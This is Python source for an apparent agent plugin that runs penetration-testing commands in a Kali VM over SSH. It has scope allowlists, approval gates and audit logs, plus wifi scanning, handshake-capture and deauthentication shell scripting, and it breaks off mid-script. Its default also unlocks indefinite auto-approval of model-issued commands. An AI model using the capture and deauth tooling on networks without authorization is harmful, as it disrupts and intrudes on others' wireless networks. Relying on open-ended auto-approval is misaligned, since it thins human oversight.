"""Aunda Parallels adapter. The Mac owns approval; a Parallels **Kali VM** owns execution —
replacing the Docker backend. Each command runs over SSH into the VM (`ssh -i <key> user@ip`),
so the VM's passed-through USB WiFi radio (monitor mode) is reachable — something Docker on
macOS cannot do.

The same three controls as the Docker plugin always apply, in this order:
  1. SCOPE — the target host and every host literal in the command must be in the allowlist
     (config `scope` + ~/.aunda/scope). Out of scope => blocked, never run.
  2. APPROVAL — every command is confirmed through Hermes' own approval gate
     (`request_tool_approval`), which surfaces on the CLI AND in the desktop / gateway UI, so the
     prompt actually pops up however Hermes is run. Pick [s]ession / [a]lways once to stop the
     per-command loop. By default (config `autoapprove_default`, on) the first command also tries
     to unlock sudo-gated auto-approve (`autoapprove_ttl`, 0 = until off) via Hermes' sudo
     prompt where one is available (CLI / registered callback); where it is not, it silently falls
     back to the normal approval popup — no hang, no re-nag. Set autoapprove_default=false to skip
     the sudo unlock. Either way approval skips only the prompt — scope and audit still apply, and
     wifi deauth needs fresh approval the first time per target per session (then it rides the open
     window). The window is the shared ~/.aunda/autoapprove token (also set by aunda_autoapprove).
     wifi_crack is offline (reads a local capture, no radio, no target traffic): it runs unprompted
     and as ONE detached job, not one approval per crack phase.
  3. AUDIT — every attempt (run, denied, blocked) is appended to <artifacts>/audit.jsonl.
The VM name, ssh target and key come from config/env, never from the model, so these tools can
only ever reach the configured Kali VM."""
import base64
import importlib.util
import json
import os
import re
import shlex
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid
from pathlib import Path
from urllib.parse import urlsplit


_mitm_spec = importlib.util.spec_from_file_location('aunda_wifi_mitm', Path(__file__).with_name('wifi_mitm.py'))
_mitm = importlib.util.module_from_spec(_mitm_spec)
_mitm_spec.loader.exec_module(_mitm)


def wifi_mitm(ctx, args, session_id="", **kwargs):
    return _mitm.handle(globals(), ctx, args, session_id)


# ---- VM / SSH backend ----------------------------------------------------------------------

def _prlctl():
    env = os.environ.get("AUNDA_PRLCTL")
    if env:
        return env
    return "/usr/local/bin/prlctl" if Path("/usr/local/bin/prlctl").exists() else "prlctl"


def _vm_name(ctx):
    name = ctx.get_config("vm", default="") or os.environ.get("AUNDA_PARALLELS_VM") or "Kali Linux 2026.2 ARM64"
    # Used only as a prlctl argument; keep it to a sane VM-name/UUID charset.
    if not re.fullmatch(r"[A-Za-z0-9 ._:{}-]+", name):
        raise ValueError("Configure a valid Parallels VM name (plugins.entries.aunda-parallels.settings.vm)")
    return name


# The VM's IP is DHCP and changes — NEVER hardcode it. Discover it from Parallels each time
# (briefly cached), using the configured user. AUNDA_PARALLELS_SSH pins it only if the operator
# explicitly sets one; config/last-known are fallbacks when discovery can't see the VM.
_VM_IP_CACHE = {"ip": None, "ts": 0.0}


def _discover_vm_ip(ctx):
    """Current IPv4 of the Kali VM as Parallels reports it (`prlctl list -f`), or None."""
    try:
        vm = _vm_name(ctx)
        proc = _prlctl_run(["list", "-a", "-f"], 15)
    except Exception:
        return None
    for line in (proc.stdout or "").splitlines():
        if vm not in line:
            continue
        for ip in re.findall(r"(?:\d{1,3}\.){3}\d{1,3}", line):
            if ip != "0.0.0.0" and not ip.startswith(("0.", "127.", "169.254.")):
                return ip
    return None


def _vm_ip(ctx):
    """Discovered VM IP, cached ~60s in-process and mirrored to ~/.aunda/vm-ip as a last-known."""
    now = time.time()
    if _VM_IP_CACHE["ip"] and now - _VM_IP_CACHE["ts"] < 60:
        return _VM_IP_CACHE["ip"]
    ip = _discover_vm_ip(ctx)
    if ip:
        _VM_IP_CACHE.update(ip=ip, ts=now)
        try:
            f = Path(os.path.expanduser("~/.aunda/vm-ip"))
            f.parent.mkdir(parents=True, exist_ok=True)
            f.write_text(ip)
        except Exception:
            pass
    return ip


def _cached_vm_ip():
    try:
        return Path(os.path.expanduser("~/.aunda/vm-ip")).read_text().strip() or None
    except Exception:
        return None


def _ssh_user(ctx):
    try:
        cfg = (ctx.get_config("ssh_target", default="") if ctx else "") or ""
    except Exception:
        cfg = ""
    pin = cfg or os.environ.get("AUNDA_PARALLELS_SSH") or ""
    if "@" in pin:
        return pin.split("@", 1)[0].strip() or "parallels"
    return (os.environ.get("AUNDA_PARALLELS_USER") or "parallels").strip()


def _ssh_target(ctx):
    """user@host for the VM. Host is auto-discovered from Parallels (DHCP-proof) — no IP is ever
    hardcoded. Order: explicit AUNDA_PARALLELS_SSH pin > live discovery > configured value >
    last-known cache. Empty string => caller reports a clear 'cannot find the VM' message."""
    pin = (os.environ.get("AUNDA_PARALLELS_SSH") or "").strip()
    if pin:
        return pin
    user = _ssh_user(ctx)
    ip = _vm_ip(ctx)
    if ip:
        return f"{user}@{ip}"
    try:
        cfg = ((ctx.get_config("ssh_target", default="") if ctx else "") or "").strip()
    except Exception:
        cfg = ""
    if cfg:
        return cfg
    cached = _cached_vm_ip()
    return f"{user}@{cached}" if cached else ""


def _ssh_key(ctx):
    raw = (ctx.get_config("ssh_key", default="") or os.environ.get("AUNDA_PARALLELS_SSH_KEY")
           or "~/.ssh/aunda_kali")
    return os.path.expanduser(raw)


def _runs_on(ctx, where="vm"):
    """A human 'which machine ran this' badge for tool results — the VM-vs-macOS UI indicator.
    where='mac' => the Mac host (GPU/offline); anything else => the Kali VM in Parallels."""
    if where == "mac":
        return "💻 Mac host (macOS)"
    try:
        return f"🐧 Kali VM (Parallels: {_vm_name(ctx)})"
    except Exception:
        return "🐧 Kali VM (Parallels)"


def _ssh_base(ctx):
    return ["ssh", "-i", _ssh_key(ctx),
            "-o", "BatchMode=yes",               # fail fast if the key is not authorized (never prompt)
            "-o", "StrictHostKeyChecking=accept-new",
            "-o", "ConnectTimeout=10",
            _ssh_target(ctx)]


def _ssh_exec(ctx, command, timeout):
    """Run `command` in the VM through a login shell. The command is quoted once for the remote
    shell, so the local argv stays a single opaque string ssh forwards verbatim."""
    remote = "bash -lc " + shlex.quote(command)
    return subprocess.run([*_ssh_base(ctx), remote], text=True, capture_output=True, timeout=timeout)


def _vm_reachable(ctx):
    """(ok, detail). ok iff SSH into the VM works right now."""
    if not _ssh_target(ctx):
        return False, ("Could not determine the Kali VM IP from Parallels — is the VM running with "
                       "Parallels Tools installed? Start it (aunda_vm_up), or pin AUNDA_PARALLELS_SSH=user@ip.")
    try:
        proc = _ssh_exec(ctx, "echo __aunda_ok__", 15)
        if proc.returncode == 0 and "__aunda_ok__" in (proc.stdout or ""):
            return True, "ssh ok"
        if proc.returncode == 255:
            return False, "ssh unreachable — enable sshd in the VM (`sudo systemctl enable ssh --now`) and authorize the key (`ssh-copy-id -i " + _ssh_key(ctx) + ".pub " + _ssh_target(ctx) + "`)"
        return False, ((proc.stderr or proc.stdout or "").strip()[-300:] or "ssh failed")
    except subprocess.TimeoutExpired:
        return False, "ssh timed out (VM down or network blocked?)"
    except Exception as exc:
        return False, str(exc)


def _prlctl_run(args, timeout=30):
    return subprocess.run([_prlctl(), *args], text=True, capture_output=True, timeout=timeout)


def _vm_state(ctx):
    """VM power state via `prlctl list` (works on Parallels Standard; `prlctl status` does not).
    Returns e.g. 'running' / 'stopped' / 'suspended', or '' if unknown."""
    try:
        vm = _vm_name(ctx)
        proc = _prlctl_run(["list", "-a", "-o", "status,name"], 20)
        for line in (proc.stdout or "").splitlines()[1:]:  # skip header
            parts = line.rstrip().split(None, 1)            # status, then name (may hold spaces)
            if len(parts) == 2 and parts[1].strip() == vm:
                return parts[0].strip()
    except Exception:
        pass
    return ""


# ---- target parsing + scope enforcement (same contract as the Docker plugin) ----------------

def _normalize_target(raw):
    raw = (raw or "").strip()
    info = {"raw": raw, "scheme": "", "host": "", "port": None, "url": ""}
    if not raw:
        return info
    if "://" in raw:
        try:
            parts = urlsplit(raw)
            info["scheme"] = parts.scheme
            info["host"] = parts.hostname or ""
            info["port"] = parts.port
        except ValueError:
            pass
        info["url"] = raw
        return info
    match = re.fullmatch(r"\[(?P<h>[^\]]+)\](?::(?P<p>\d+))?", raw)  # [ipv6]:port
    if match:
        info["host"] = match.group("h")
        info["port"] = int(match.group("p")) if match.group("p") else None
    elif raw.count(":") == 1:
        host, port = raw.rsplit(":", 1)
        if port.isdigit():
            info["host"], info["port"] = host, int(port)
        else:
            info["host"] = raw
    else:
        info["host"] = raw
    return info


_LOOPBACK = {"localhost", "127.0.0.1", "::1", "0.0.0.0"}  # VM-local, not a net target


def _scope_hosts(ctx):
    hosts = set()
    raw = ctx.get_config("scope", default="") or ""
    hosts |= {h.strip().lower() for h in re.split(r"[,\s]+", raw) if h.strip()}
    try:
        f = Path(os.path.expanduser("~/.aunda/scope"))
        if f.exists():
            hosts |= {l.strip().lower() for l in f.read_text().splitlines()
                      if l.strip() and not l.strip().startswith("#")}
    except Exception:
        pass
    return hosts


def _hosts_in_command(command):
    found = set()
    for m in re.finditer(r'https?://([^/\s:"\'`]+)', command):
        found.add(m.group(1).lower())
    for m in re.finditer(r'\b(\d{1,3}(?:\.\d{1,3}){3})\b', command):
        found.add(m.group(1).lower())
    return found


def _scope_check(ctx, target, command):
    allow = _scope_hosts(ctx)
    if not allow:
        return True, "scope: UNRESTRICTED (set AUNDA_SCOPE / ~/.aunda/scope to lock)"
    tinfo = _normalize_target(target)
    th = (tinfo["host"] or "").lower()
    if th and th not in allow and th not in _LOOPBACK:
        return False, f"target host '{th}' not in scope {sorted(allow)}"
    for h in _hosts_in_command(command):
        if h not in allow and h not in _LOOPBACK:
            return False, f"command references out-of-scope host '{h}' (scope {sorted(allow)})"
    return True, f"scope OK {sorted(allow)}"


# ---- auto-approve (shared token with the Docker plugin) ------------------------------------

def _autoapprove_left():
    """Seconds remaining; -1 means unlocked until explicitly switched off."""
    try:
        raw = Path(os.path.expanduser("~/.aunda/autoapprove")).read_text().strip()
        if raw == "unlimited":
            return -1
        expiry = float(raw)
        return max(0, int(expiry - time.time()))
    except Exception:
        return 0


# Sessions that declined the one-time auto-unlock this process — so we never re-prompt the
# sudo dialog on every command; they fall back to the normal per-command approval instead.
_autoapprove_declined: set = set()

# (session_id, bssid) pairs for which a human already approved deauth this session. deauth stays
# gated — but only ONCE per target per authorized session, not on every single capture call.
# Honoured only while the auto-approve window is open; a new target or a new/expired session
# re-prompts. This trims the repeated-consent nag without weakening the real disruption gate.
_deauth_approved: set = set()


def _autoapprove_ttl(ctx):
    ttl = int(ctx.get_config("autoapprove_ttl", default=0))
    if ttl < 0:
        raise ValueError("autoapprove_ttl must be >= 0 (0 = until off)")
    return ttl


def _autoapprove_default(ctx):
    """Config `autoapprove_default` (default ON): when a command needs approval and the window
    is closed, unlock auto-approve once via the sudo-password prompt instead of asking per
    command. Set to false/0/off to keep the old per-command approval behaviour."""
    v = ctx.get_config("autoapprove_default", default=True)
    return str(v).strip().lower() not in ("0", "false", "no", "off", "")


def _sudo_authenticate():
    """Confirm the operator by validating their Mac password with `sudo -v`, collecting it
    through Hermes' OWN in-UI sudo prompt (hidden, redacted from logs, piped straight to sudo,
    never stored or returned). Falls back to sudo's tty prompt when Hermes runs from a real
    terminal. Returns 'ok' | 'wrong' | 'skipped' | 'notty'."""
    try:  # private Hermes seam, verified against the installed CLI; except fails closed below
        from tools.terminal_tool import _get_sudo_password_callback
        has_cb = _get_sudo_password_callback() is not None
    except Exception:
        has_cb = False
    if has_cb:  # Hermes can show a hidden sudo prompt (CLI panel / registered callback)
        password = ""
        try:
            from tools.terminal_tool_sudo import _prompt_for_sudo_password
            password = _prompt_for_sudo_password(command="sudo -v   (unlock Aunda auto-approve)") or ""
        except Exception:
            password = ""
        if not password:
            return "skipped"
        try:
            proc = subprocess.run(["sudo", "-S", "-p", "", "-v"], input=password + "\n",
                                  text=True, capture_output=True, timeout=30)
        finally:
            password = ""  # drop the plaintext immediately
        return "ok" if proc.returncode == 0 else "wrong"
    if sys.stdin.isatty():  # a real terminal: let sudo prompt there
        return "ok" if subprocess.run(["sudo", "-v"], timeout=120).returncode == 0 else "wrong"
    return "notty"  # no sudo prompt possible here — caller falls back to the approval popup


def _unlock_autoapprove(ctx, session_id):
    """Switch auto-approve ON for the window by confirming sudo (the Hermes password prompt),
    then writing the shared ~/.aunda/autoapprove token. True if now unlocked. A decline is
    remembered for the session so the user is not re-prompted on every command."""
    if _autoapprove_left() != 0:
        return True
    if session_id in _autoapprove_declined:
        return False
    ttl = _autoapprove_ttl(ctx)
    outcome = _sudo_authenticate()
    if outcome == "ok":
        tok = Path(os.path.expanduser("~/.aunda/autoapprove"))
        tok.parent.mkdir(parents=True, exist_ok=True)
        tok.write_text("unlimited" if ttl == 0 else str(time.time() + ttl * 60))
        _audit(ctx, {"ts": time.time(), "event": "autoapprove_on", "minutes": ttl,
                     "session": session_id, "via": "auto-default"})
        return True
    _autoapprove_declined.add(session_id)
    _audit(ctx, {"ts": time.time(), "event": "autoapprove_auto_declined",
                 "reason": outcome, "session": session_id})
    return False


# ---- artifacts + audit (same files as the Docker plugin) -----------------------------------

def _artifacts_base(ctx):
    return Path(ctx.get_config("artifacts_dir", default="") or os.path.expanduser("~/.aunda/artifacts"))


def _save_artifact(ctx, session_id, record):
    try:
        directory = _artifacts_base(ctx) / (session_id or "_default")
        directory.mkdir(parents=True, exist_ok=True)
        (directory / f"{record['run_id']}.json").write_text(
            json.dumps(record, ensure_ascii=False, indent=2))
    except Exception:
        pass


def _audit(ctx, entry):
    try:
        logp = _artifacts_base(ctx) / "audit.jsonl"
        logp.parent.mkdir(parents=True, exist_ok=True)
        entry.setdefault("user", os.environ.get("USER", ""))
        entry.setdefault("backend", "parallels")
        with logp.open("a", encoding="utf-8") as handle:
            handle.write(json.dumps(entry, ensure_ascii=False) + "\n")
    except Exception:
        pass


def ask_once(command, description, rule_key="aunda_vm_run"):
    """Human approval through Hermes' transport-agnostic gate (request_tool_approval): it surfaces
    on the CLI prompt AND the desktop / gateway UI — unlike the CLI-only prompt_dangerous_approval,
    which never pops up under the app. `rule_key` sets the allowlist grain: a STABLE key lets the
    user pick [s]ession / [a]lways once to stop the per-command loop; a UNIQUE-per-call key forces
    a fresh prompt every time (deauth). Falls back to the CLI prompt on older Hermes; fails closed
    (no approval) when no human or gateway can be reached."""
    try:  # the documented plugin approval entry point; handles CLI + gateway + fail-closed
        from tools.approval import request_tool_approval
        from tools.terminal_tool import _get_approval_callback
        res = request_tool_approval("aunda_vm_run", description, rule_key=rule_key,
                                    approval_callback=_get_approval_callback())
        return bool(res.get("approved"))
    except Exception:
        pass
    try:  # legacy CLI-only Hermes
        from tools.terminal_tool import _get_approval_callback
        from tools.approval_prompt import prompt_dangerous_approval
        callback = _get_approval_callback()
        if callback is None and not sys.stdin.isatty():
            return False
        return prompt_dangerous_approval(command, description, allow_permanent=False,
                                         allow_session=False, approval_callback=callback) == "once"
    except Exception:
        return False


# ---- lifecycle -----------------------------------------------------------------------------

def up(ctx, args, session_id="", **kwargs):
    try:
        vm = _vm_name(ctx)
        state = _vm_state(ctx)
        note = None
        if state != "running":
            out = ((lambda p: (p.stdout or "") + (p.stderr or ""))(_prlctl_run(["start", vm], 60))).strip()
            if "Pro or Business" in out:
                note = "prlctl start needs Parallels Pro/Business — start the VM from the Parallels GUI, then retry."
            state = _vm_state(ctx) or state
        ok, detail = _vm_reachable(ctx)
        res = {"vm": vm, "vm_state": state or "unknown", "ssh": "ok" if ok else detail}
        if note:
            res["note"] = note
        return json.dumps(res, ensure_ascii=False)
    except FileNotFoundError:
        return json.dumps({"error": "prlctl not found — is Parallels Desktop installed?"})
    except Exception as exc:
        return json.dumps({"error": str(exc)})


def down(ctx, args, session_id="", **kwargs):
    try:
        vm = _vm_name(ctx)
        out = ((lambda p: (p.stdout or "") + (p.stderr or ""))(_prlctl_run(["stop", vm], 90))).strip()
        if "Pro or Business" in out:
            return json.dumps({"vm": vm, "status": _vm_state(ctx) or "unknown",
                               "note": "prlctl stop needs Parallels Pro/Business — stop the VM from the Parallels GUI."},
                              ensure_ascii=False)
        return json.dumps({"vm": vm, "status": "stopped", "prlctl": out[-300:]}, ensure_ascii=False)
    except Exception as exc:
        return json.dumps({"error": str(exc)})


def status(ctx, args, session_id="", **kwargs):
    try:
        vm = _vm_name(ctx)
        vm_state = _vm_state(ctx) or "unknown"
        ok, detail = _vm_reachable(ctx)
        directory = _artifacts_base(ctx) / (session_id or "_default")
        files = sorted(directory.glob("*.json"), key=lambda p: p.stat().st_mtime,
                       reverse=True)[:20] if directory.exists() else []
        records = []
        for path in files:
            try:
                data = json.loads(path.read_text())
                records.append({k: data.get(k) for k in
                                ("run_id", "target", "command", "approval", "returncode", "ts")})
            except Exception:
                continue
        return json.dumps({"vm": vm, "vm_state": vm_state, "ssh_reachable": ok, "ssh_detail": detail,
                           "ssh_target": _ssh_target(ctx), "auto_approve_seconds_left": _autoapprove_left(),
                           "records": records}, ensure_ascii=False)
    except Exception as exc:
        return json.dumps({"error": str(exc)})


# ---- run a command in the VM ---------------------------------------------------------------

def run_command(ctx, args, session_id="", **kwargs):
    run_id = uuid.uuid4().hex[:12]
    try:
        vm = _vm_name(ctx)
        command = (args.get("command") or "").strip()
        target = args.get("target") or ""
        explanation = args.get("explanation") or ""
        timeout = int(args.get("timeout", 300))
        if not command:
            raise ValueError("Empty command")

        in_scope, scope_msg = _scope_check(ctx, target, command)
        if not in_scope:
            _audit(ctx, {"ts": time.time(), "run_id": run_id, "session": session_id,
                         "target": target, "command": command, "mode": "blocked", "reason": scope_msg})
            return json.dumps({"error": f"Out of scope — not run. {scope_msg}", "run_id": run_id})

        ok, detail = _vm_reachable(ctx)
        if not ok:
            _audit(ctx, {"ts": time.time(), "run_id": run_id, "session": session_id,
                         "target": target, "command": command, "mode": "blocked", "reason": f"vm unreachable: {detail}"})
            return json.dumps({"error": f"Kali VM unreachable — command NOT run. {detail}", "run_id": run_id})

        tinfo = _normalize_target(target)
        tgt_desc = target or "(unspecified)"
        if tinfo["host"]:
            parsed = f"host={tinfo['host']}" + (f" port={tinfo['port']}" if tinfo["port"] else "")
            tgt_desc = f"{target}  [{parsed}]"
        description = (f"Run inside Parallels Kali VM '{vm}' ({_ssh_target(ctx)}); target: {tgt_desc}; "
                       f"timeout: {timeout}s; {scope_msg}\n{explanation}")

        if _autoapprove_left() != 0:
            mode = "auto"
        elif _autoapprove_default(ctx) and _unlock_autoapprove(ctx, session_id):
            mode = "auto"
        elif ask_once(command, description):
            mode = "manual"
        else:
            _audit(ctx, {"ts": time.time(), "run_id": run_id, "session": session_id,
                         "target": target, "command": command, "mode": "denied"})
            return json.dumps({"denied": True, "run_id": run_id,
                               "message": "No human approval; command was not run. Do not retry without user instruction."})

        proc = _ssh_exec(ctx, command, timeout + 30)
        record = {"run_id": run_id, "session_id": session_id, "target": target,
                  "target_info": tinfo, "command": command, "approval": mode, "scope": scope_msg,
                  "backend": "parallels", "runs_on": _runs_on(ctx, "vm"), "vm": vm,
                  "returncode": proc.returncode,
                  "stdout": proc.stdout, "stderr": proc.stderr[-4000:], "ts": time.time()}
        _save_artifact(ctx, session_id, record)
        _audit(ctx, {"ts": record["ts"], "run_id": run_id, "session": session_id,
                     "target": target, "command": command, "mode": mode, "returncode": proc.returncode})
        return json.dumps(record, ensure_ascii=False)
    except subprocess.TimeoutExpired:
        return json.dumps({"error": "ssh exec timed out; execution state in the VM is unknown. "
                           "Check status; do not auto-retry.", "run_id": run_id})
    except Exception as exc:
        return json.dumps({"error": str(exc), "run_id": run_id})


# ---- wifi: authorized-network scope --------------------------------------------------------
# A SEPARATE, fail-closed allowlist for wireless targets (ESSID or BSSID), kept on the Mac at
# ~/.aunda/wifi-scope. Unlike host scope (empty = unrestricted + warn), an EMPTY wifi-scope
# authorizes NOTHING — capture/deauth refuse until you add the AP you are authorized to test.

_WIFI_CAP_DIR = "/tmp/aunda_wifi"


def _wifi_scope_file():
    return Path(os.path.expanduser("~/.aunda/wifi-scope"))


def _wifi_scope():
    out = set()
    try:
        f = _wifi_scope_file()
        if f.exists():
            for line in f.read_text().splitlines():
                line = line.strip()
                if line and not line.startswith("#"):
                    out.add(line.lower())
    except Exception:
        pass
    return out


def _wifi_authorized(bssid, essid):
    """Fail-closed: authorized only if the BSSID or ESSID is in ~/.aunda/wifi-scope."""
    scope = _wifi_scope()
    if not scope:
        return False, ("wifi-scope is EMPTY — no wireless target is authorized. Add the AP you "
                       "have written authorization to test: wifi_scope(action='add', target='<ESSID or BSSID>').")
    cand = {x for x in [(bssid or "").lower(), (essid or "").lower()] if x}
    if cand & scope:
        return True, "authorized (target in wifi-scope)"
    return False, (f"target (bssid={bssid or '-'}, essid={essid or '-'}) is NOT in wifi-scope "
                   f"{sorted(scope)} — refused (authorized networks only).")


def _is_bssid(s):
    return bool(re.fullmatch(r"(?i)([0-9a-f]{2}:){5}[0-9a-f]{2}", (s or "").strip()))


def wifi_scope(ctx, args, session_id="", **kwargs):
    """Manage the authorized-wireless allowlist ~/.aunda/wifi-scope (status|add|remove|clear)."""
    action = (args.get("action") or "status").lower()
    target = (args.get("target") or "").strip()
    f = _wifi_scope_file()
    try:
        cur = []
        if f.exists():
            cur = [l.strip() for l in f.read_text().splitlines() if l.strip() and not l.strip().startswith("#")]
        if action == "status":
            return json.dumps({"wifi_scope": cur, "file": str(f)}, ensure_ascii=False)
        if action == "clear":
            f.parent.mkdir(parents=True, exist_ok=True)
            f.write_text("")
            _audit(ctx, {"ts": time.time(), "event": "wifi_scope_clear", "session": session_id})
            return json.dumps({"wifi_scope": [], "status": "cleared"})
        if action in ("add", "remove"):
            if not target:
                return json.dumps({"error": "target (ESSID or BSSID) required for add/remove"})
            # Adding a target GRANTS authorization to attack it, so the model may never do it on
            # its own — a human must approve each add (a unique rule_key so it can't be suppressed).
            # remove only narrows authorization, so it needs no gate.
            if action == "add" and not ask_once(
                    f"wifi_scope add {target}",
                    f"Authorize a NEW wireless target for capture/deauth: '{target}'. Only add a network you "
                    f"own or have written authorization to test. Add it to ~/.aunda/wifi-scope?",
                    rule_key=f"wifi_scope_add:{uuid.uuid4().hex}"):
                _audit(ctx, {"ts": time.time(), "event": "wifi_scope_add_denied", "target": target,
                             "session": session_id})
                return json.dumps({"denied": True, "target": target,
                                   "message": "wifi_scope add needs human approval — not added. The operator "
                                              "must authorize a new wireless target; the model cannot self-authorize."})
            kept = [x for x in cur if x.lower() != target.lower()]
            if action == "add":
                kept.append(target)
            new = sorted(set(kept))
            f.parent.mkdir(parents=True, exist_ok=True)
            f.write_text("\n".join(new) + ("\n" if new else ""))
            _audit(ctx, {"ts": time.time(), "event": f"wifi_scope_{action}", "target": target, "session": session_id})
            return json.dumps({"wifi_scope": new, "status": action}, ensure_ascii=False)
        return json.dumps({"error": "action must be status | add | remove | clear"})
    except Exception as exc:
        return json.dumps({"error": str(exc)})


# ---- wifi: scan + pick (no typing an ESSID/BSSID) ------------------------------------------

def wifi_scan(ctx, args, session_id="", **kwargs):
    """Discover APs on the air itself and return a pickable list, so the operator never hand-types
    an ESSID/BSSID (which also removes the 'typed Name:MAC is not proof' problem). Passive
    neighbourhood scan — no target, no deauth — so it needs no approval; it is audited. The caller
    shows the `options` to the user, and on their pick calls wifi_scope(add, target=...) +
    wifi_capture with the chosen BSSID."""
    run_id = uuid.uuid4().hex[:12]
    try:
        iface = ctx.get_config("wifi_iface", default="wlan0") or "wlan0"
        duration = max(10, min(int(args.get("duration", 15)), 60))
        ok_vm, detail = _vm_reachable(ctx)
        if not ok_vm:
            return json.dumps({"error": f"Kali VM unreachable — not run. {detail}", "run_id": run_id})
        aps, _tail = _scan_aps(ctx, iface, duration)
        if aps is None:
            return json.dumps({"error": "monitor mode could not be enabled for the scan (adapter passed "
                               "through to the VM? driver loaded?)", "run_id": run_id})
        scope = _wifi_scope()
        # strongest first (nearer 0 dBm = closer); label but keep hidden-ESSID rows pickable by BSSID
        aps = sorted(aps, key=_power_val, reverse=True)
        options = []
        for i, ap in enumerate(aps, 1):
            essid = ap["essid"] or ""
            in_scope = bool({essid.lower(), ap["bssid"]} & scope) if scope else False
            options.append({"index": i, "essid": essid or "(hidden)", "bssid": ap["bssid"],
                            "channel": ap["channel"], "power": ap["power"], "privacy": ap["privacy"],
                            "in_scope": in_scope})
        _audit(ctx, {"ts": time.time(), "run_id": run_id, "session_id": session_id, "event": "wifi_scan",
                     "count": len(options)})
        return json.dumps({"run_id": run_id, "runs_on": _runs_on(ctx, "vm"), "count": len(options), "options": options,
                           "hint": "Show these to the user and let them pick one. On their choice, call "
                                   "wifi_scope(action='add', target=<essid or bssid>) — which asks them to "
                                   "confirm authorization — then wifi_capture with that bssid. A '(hidden)' "
                                   "ESSID is still selectable by its bssid."},
                          ensure_ascii=False)
    except Exception as exc:
        return json.dumps({"error": str(exc), "run_id": run_id})


# ---- wifi: capture (authorized AP only) ----------------------------------------------------

def _radio_guard_script():
    """PHY lock shared with wifi_lab_runner; restore the original interface on exit."""
    return r'''
umask 077
PHY=$(basename "$(readlink -f "/sys/class/net/$IFACE/phy80211" 2>/dev/null)")
case "$PHY" in phy[0-9]*) ;; *) echo ERROR=adapter_unavailable; exit 1;; esac
command -v flock >/dev/null || { echo ERROR=missing_flock; exit 1; }
mkdir -p "$HOME/.aunda/radio-locks" || exit 1
LOCK="$HOME/.aunda/radio-locks/$PHY.lock"
[ ! -L "$LOCK" ] || { echo ERROR=invalid_radio_lock; exit 1; }
exec 9>"$LOCK" || exit 1
flock -n 9 || { echo ERROR=radio_busy; exit 1; }
ORIG_TYPE=$(iw dev "$IFACE" info 2>/dev/null | awk '$1=="type"{print $2}')
[ -n "$ORIG_TYPE" ] || { echo ERROR=adapter_unavailable; exit 1; }
ORIG_UP=0; ip -o link show dev "$IFACE" | grep -qE '<([^>]*,)?UP(,|>)' && ORIG_UP=1
ORIG_FREQ=$(iw dev "$IFACE" info 2>/dev/null | awk '/channel/{gsub(/[()]/,"",$3); print $3; exit}')
ORIG_POWER=$(iw dev "$IFACE" get power_save 2>/dev/null | awk '/Power save:/{print $3}')
MON=""; DJOB=""; RADIO_CHANGED=0
radio_cleanup() {
  trap '' TERM INT HUP
  if [ "$RADIO_CHANGED" != 1 ]; then echo CLEANUP=not_needed; return; fi
  [ -z "$DJOB" ] || { kill "$DJOB" 2>/dev/null; wait "$DJOB" 2>/dev/null; }
  [ -z "$MON" ] || sudo -n airmon-ng stop "$MON" >/dev/null 2>&1
  sudo -n ip link set dev "$IFACE" down >/dev/null 2>&1
  sudo -n iw dev "$IFACE" set type "$ORIG_TYPE" >/dev/null 2>&1
  if [ "$ORIG_UP" = 1 ]; then sudo -n ip link set dev "$IFACE" up >/dev/null 2>&1; fi
  [ -z "$ORIG_FREQ" ] || [ "$ORIG_TYPE" != monitor ] || sudo -n iw dev "$IFACE" set freq "$ORIG_FREQ" >/dev/null 2>&1
  [ -z "$ORIG_POWER" ] || sudo -n iw dev "$IFACE" set power_save "$ORIG_POWER" >/dev/null 2>&1
  RESTORED=$(iw dev "$IFACE" info 2>/dev/null | awk '$1=="type"{print $2}')
  RESTORED_UP=0; ip -o link show dev "$IFACE" 2>/dev/null | grep -qE '<([^>]*,)?UP(,|>)' && RESTORED_UP=1
  if [ "$RESTORED" = "$ORIG_TYPE" ] && [ "$RESTORED_UP" = "$ORIG_UP" ]; then echo CLEANUP=ok; else echo CLEANUP=failed; fi
}
trap radio_cleanup EXIT
trap 'echo STOPPED=yes; exit 130' TERM INT HUP
'''


def _guard_radio_script(script):
    script = script.replace('\nsudo -n airmon-ng stop "$MON" >/dev/null 2>&1\n', '\n')
    script = script.replace('mkdir -p "$(dirname "$OUT")"', _radio_guard_script() + '\nmkdir -p "$(dirname "$OUT")"', 1)
    script = script.replace('MON=$(iw dev | awk \'/Interface/{i=$2}/type monitor/{print i}\' | head -1)',
                            r'''MON=$(iw dev | awk -v phy="${PHY#phy}" '/^phy#/{p=substr($1,5)} /Interface/{i=$2} p==phy && /type monitor/{print i; exit}')''')
    script = script.replace('sudo -n airmon-ng start "$IFACE"', 'RADIO_CHANGED=1\nsudo -n airmon-ng start "$IFACE"')
    script = script.replace('timeout -k 5 "$DUR" sudo -n hcxdumptool', 'RADIO_CHANGED=1\ntimeout -k 5 "$DUR" sudo -n hcxdumptool')
    # EXIT cleanup runs for normal completion, errors and cancellation.
    return script


def _capture_script(iface, bssid, channel, out, duration, deauth, client):
    """Bounded, self-terminating capture (the design lesson from one-shot SSH: wrap airodump in
    `timeout` so it ends and writes its file). Monitor on -> optional channel probe -> targeted
    capture -> optional gated deauth bursts (aireplay --deauth sends a fixed count and exits) ->
    handshake/PMKID check -> monitor off. airmon-ng/airodump/aireplay/iw run via NOPASSWD sudo;
    aircrack-ng/hcxpcapngtool need no root."""
    tpl = r'''
set +e
IFACE=@IFACE@; BSSID=@BSSID@; CH=@CH@; DUR=@DUR@; OUT=@OUT@; DEAUTH=@DEAUTH@; CLIENT=@CLIENT@
mkdir -p "$(dirname "$OUT")"
sudo -n airmon-ng start "$IFACE" >/dev/null 2>&1
MON=$(iw dev | awk '/Interface/{i=$2}/type monitor/{print i}' | head -1)
if [ -z "$MON" ]; then echo "MON=NONE"; exit 0; fi
echo "MON=$MON"
# Monitor-mode capture needs power save OFF, or the adapter sleeps between beacons and drops the
# very EAPOL frames we are trying to catch. airmon-ng does not always clear it.
sudo -n iw dev "$MON" set power_save off >/dev/null 2>&1 || iwconfig "$MON" power off >/dev/null 2>&1
echo "POWERSAVE=$(iw dev "$MON" get power_save 2>/dev/null | grep -oE 'on|off' | head -1)"
# Always probe first: confirm the BSSID is really on air, and learn its channel + the ESSID it
# actually broadcasts. A user-typed "Name:MAC" is NOT proof the MAC is that network's BSSID.
timeout -k 3 12 sudo -n airodump-ng --bssid "$BSSID" --output-format csv -w "$OUT.scan" "$MON" >/dev/null 2>&1
